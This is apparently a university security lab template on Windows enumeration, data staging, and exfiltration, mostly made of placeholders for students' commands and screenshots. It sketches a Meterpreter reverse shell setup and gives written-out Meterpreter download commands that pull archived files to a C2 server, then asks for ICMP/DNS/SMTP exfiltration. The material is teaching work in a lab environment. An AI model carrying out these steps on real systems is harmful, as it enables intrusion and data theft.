# SEC335 Lab: Data Staging and Exfiltration

## Task 1: Enumeration (30 pts)

### Environment Setup

Confirm access to the Windows 10 VM as `champuser` and create the working directory for output files.

```powershell
mkdir C:\temp
```
<img width="XXX" height="XXX" alt="temp folder created" src="" />

### Enumeration Script

Save all 12 commands to a single script (`.bat` or `.ps1`) that redirects each command's output to its own file in `C:\temp\`.

```powershell
# Paste your full enumeration script here
```
<img width="XXX" height="XXX" alt="enumeration script contents" src="" />

Run the script as `champuser` and confirm the output files were created.

```powershell
dir C:\temp
```
<img width="XXX" height="XXX" alt="output files listed in C:\temp" src="" />

### Command 1 — Current user, groups, and privileges

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 1 output" src="" />

### Command 2 — Running processes

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 2 output" src="" />

### Command 3 — Open network sockets and connections

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 3 output" src="" />

### Command 4 — Running services

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 4 output" src="" />

### Command 5 — All local user accounts

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 5 output" src="" />

### Command 6 — All local groups

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 6 output" src="" />

### Command 7 — Users in the Administrators group

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 7 output" src="" />

### Command 8 — Network configuration (IP, gateway, DNS)

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 8 output" src="" />

### Command 9 — Firewall policies

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 9 output" src="" />

### Command 10 — ARP table

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 10 output" src="" />

### Command 11 — SMB sessions

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 11 output" src="" />

### Command 12 — System information

```powershell
# command + flags
```
<img width="XXX" height="XXX" alt="command 12 output" src="" />

### Additional LOLBin Research (5 commands)

For each: command + flags, what it gathers, why an attacker wants it.

**LOLBin 1: [name]**
- Command: `...`
- Gathers: ...
- Attacker value: ...

**LOLBin 2: [name]**
- Command: `...`
- Gathers: ...
- Attacker value: ...

**LOLBin 3: [name]**
- Command: `...`
- Gathers: ...
- Attacker value: ...

**LOLBin 4: [name]**
- Command: `...`
- Gathers: ...
- Attacker value: ...

**LOLBin 5: [name]**
- Command: `...`
- Gathers: ...
- Attacker value: ...

### Compression — All 4 Tools

Compress all Task 1 output files into one archive using each tool below, with a screenshot of each run.

**7-Zip (command-line)**

```powershell
# 7z command
```
<img width="XXX" height="XXX" alt="7-Zip archive creation" src="" />

**tar (native Windows)**

```powershell
# tar command
```
<img width="XXX" height="XXX" alt="tar archive creation" src="" />

**PowerShell Compress-Archive**

```powershell
# Compress-Archive command
```
<img width="XXX" height="XXX" alt="Compress-Archive output" src="" />

**makecab**

```powershell
# makecab command
```
<img width="XXX" height="XXX" alt="makecab output" src="" />

Confirm all four archives exist in `C:\temp\`.

```powershell
dir C:\temp\*.7z, C:\temp\*.tar, C:\temp\*.zip, C:\temp\*.cab
```
<img width="XXX" height="XXX" alt="all four archives listed" src="" />

---

## Task 2: Exfiltration via C2 Channel (30 pts)

### Part A: Reverse Shell Setup (10 pts)

Generate a Meterpreter payload for the Windows VM on a non-default port (not 4444).

```bash
msfvenom ...
```
<img width="XXX" height="XXX" alt="msfvenom payload generation" src="" />

Start the listener on the Kali/C2 server.

```bash
msfconsole -x "..."
```
<img width="XXX" height="XXX" alt="listener started" src="" />

Run the payload on the Windows VM and confirm the Meterpreter session opens.

<img width="XXX" height="XXX" alt="Meterpreter session established" src="" />

### Part B: File Exfiltration (20 pts)

Download each archive from `C:\temp\` to the C2 server using Meterpreter's `download` command.

```
meterpreter > download C:\\temp\\archive1.7z /root/loot/
meterpreter > download C:\\temp\\archive2.tar /root/loot/
meterpreter > download C:\\temp\\archive3.zip /root/loot/
meterpreter > download C:\\temp\\archive4.cab /root/loot/
```
<img width="XXX" height="XXX" alt="successful download of each archive" src="" />

Verify each file transferred completely and check sizes on the Kali side.

```bash
ls -la /root/loot/
```
<img width="XXX" height="XXX" alt="ls -la showing transferred files with correct sizes" src="" />

---

## Task 3: Archive Decompression and Verification (20 pts)

Decompress each archive on the Kali/C2 server.

```bash
# decompression command for archive 1 (7z)
# decompression command for archive 2 (tar)
# decompression command for archive 3 (zip)
# decompression command for archive 4 (cab)
```
<img width="XXX" height="XXX" alt="decompression commands running" src="" />

Open one file from each decompressed archive and verify contents match the original output.

```bash
cat /root/loot/extracted1/<file>
cat /root/loot/extracted2/<file>
cat /root/loot/extracted3/<file>
cat /root/loot/extracted4/<file>
```
<img width="XXX" height="XXX" alt="verified file contents match original" src="" />

> Note: This section also requires a **video** submission showing each decompression command running, the extracted files, and one file from each archive opened and readable. Link it here.

**Video link:** `[insert link]`

### Questions to Answer

**Which archive format produced the smallest file?**
[Answer with file size comparison]

**Which compression tool was easiest to use?**
[Answer]

---

## Task 4: Non-Standard Protocol Exfiltration (20 pts)

### Method 1: [ICMP / DNS / SMTP — choose one]

Brief description of the tool/technique used.

```bash
# setup and exfiltration commands
```
<img width="XXX" height="XXX" alt="method 1 exfiltration in progress" src="" />

> Video required: exfiltration method working. **Video link:** `[insert link]`

Decompress the exfiltrated archive on Kali and verify contents.

```bash
# decompression + cat command
```
<img width="XXX" height="XXX" alt="method 1 archive verified readable" src="" />

### Method 2: [ICMP / DNS / SMTP — choose the other]

Brief description of the tool/technique used.

```bash
# setup and exfiltration commands
```
<img width="XXX" height="XXX" alt="method 2 exfiltration in progress" src="" />

> Video required: exfiltration method working. **Video link:** `[insert link]`

Decompress the exfiltrated archive on Kali and verify contents.

```bash
# decompression + cat command
```
<img width="XXX" height="XXX" alt="method 2 archive verified readable" src="" />

---

## Reflection

**1. What did you like the most about this exercise?**
[Answer]

**2. What did you like the least about this exercise?**
[Answer]